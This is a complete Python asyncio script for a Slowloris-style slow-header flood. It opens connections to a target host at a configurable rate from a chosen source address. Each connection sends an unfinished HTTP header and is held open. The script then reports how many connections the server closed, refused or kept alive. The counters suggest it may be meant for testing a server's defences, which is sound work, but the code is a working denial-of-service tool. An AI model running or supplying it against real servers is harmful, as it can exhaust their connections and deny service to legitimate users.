import asyncio
import sys

host, port, source, seconds, rate = sys.argv[1], int(sys.argv[2]), sys.argv[3], int(sys.argv[4]), int(sys.argv[5])
opened = 0
refused = 0
closed_by_server = 0
alive = 0
peak = 0


async def one():
    global opened, refused, closed_by_server, alive, peak
    try:
        reader, writer = await asyncio.open_connection(host, port, local_addr=(source, 0))
        writer.write(b"GET / HTTP/1.1\r\nHost: x\r\nX-Slow: ")
        await writer.drain()
        opened += 1
        alive += 1
        peak = max(peak, alive)
        try:
            data = await asyncio.wait_for(reader.read(1), 40)
            if not data:
                closed_by_server += 1
                alive -= 1
        except asyncio.TimeoutError:
            pass
        except OSError:
            closed_by_server += 1
            alive -= 1
        writer.close()
    except OSError:
        refused += 1


async def main():
    tasks = []
    for _ in range(seconds):
        for _ in range(rate):
            tasks.append(asyncio.create_task(one()))
            await asyncio.sleep(1 / rate)
    await asyncio.sleep(2)
    print(f"flood attempted={len(tasks)} opened={opened} closed_by_server={closed_by_server} refused={refused} most_alive_at_once={peak}")
    for task in tasks:
        task.cancel()


asyncio.run(main())
